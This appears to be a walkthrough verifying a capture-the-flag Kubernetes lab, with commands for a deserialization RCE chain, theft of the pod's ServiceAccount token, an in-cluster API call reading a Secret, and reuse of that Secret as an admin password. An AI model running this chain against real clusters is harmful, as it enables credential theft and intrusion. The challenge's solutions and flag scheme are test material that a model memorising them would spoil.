# Cloudbreak Pipeline — K8s Edge — live-platform walkthrough

Fully verified 2026-12-18 against a real orchestrator-provisioned
instance on a real Kubernetes cluster (kubernetes backend): all 10
real flags obtained via genuine exploitation, including the real RBAC
grant/ServiceAccount-token theft step, no shortcuts. No bugs found —
nothing needed fixing. (An earlier pass in this environment could only
partially check this box, blocked on kubeconfig and container-image
access to the test cluster — both since resolved; this supersedes
that partial result.)

```
curl http://<host>:<port>/           # Flag 1
curl http://<host>:<port>/docs       # Flag 2

# A malformed-but-valid-base64 body isn't a real serialized object --
# the app's own verbose error reveals the vulnerable class/field:
POST /sync/import  <garbage base64>
# -> Flag 3, names SyncTask / postImportCommand

# Real insecure-deserialization RCE via a crafted gadget targeting
# that class/field -- reads local files first:
<RCE> cat /opt/app/data/rce-proof.txt       # Flag 4
<RCE> cat /opt/app/data/ops-notes.txt       # Flag 5 -- points at the mounted
                                             #   ServiceAccount token + Secret "nimbus-k8s-secrets"

# Steal the pod's own auto-mounted default ServiceAccount token via
# the same RCE, use it against the real in-cluster Kubernetes API:
<RCE> TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
<RCE> NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
<RCE> curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
        -H "Authorization: Bearer $TOKEN" \
        https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets/nimbus-k8s-secrets
# -> the Secret's base64 "value" field decodes to Flag 6

# That stolen Secret value IS the admin console's Basic-Auth password
# (wrong password confirmed denied: HTTP 401):
curl -u admin:<stolen-secret-value> http://<host>:<port>/admin       # Flag 7
curl -u admin:<stolen-secret-value> http://<host>:<port>/admin/ops   # Flag 8

# Flags 9-10: two more local files via the same original RCE.
<RCE> cat /opt/app/data/decommission-notes.txt /opt/app/data/compromise-complete.txt
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-expert-k8sedge:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`. Verified via
`tests/test_phase22_cloudbreak_expert_k8sedge.py` run for real against
a live k3s cluster (`KUBECONFIG` pointed at a readable copy of the
cluster's kubeconfig; the box's Docker-built image imported into the
cluster's own containerd store via `docker save | k3s ctr images
import -`, since k3s's containerd and the Docker daemon have separate
image stores on this host — that import step is required once per
image on any host where images are built with plain `docker build`
rather than pushed to a registry the cluster can pull from).
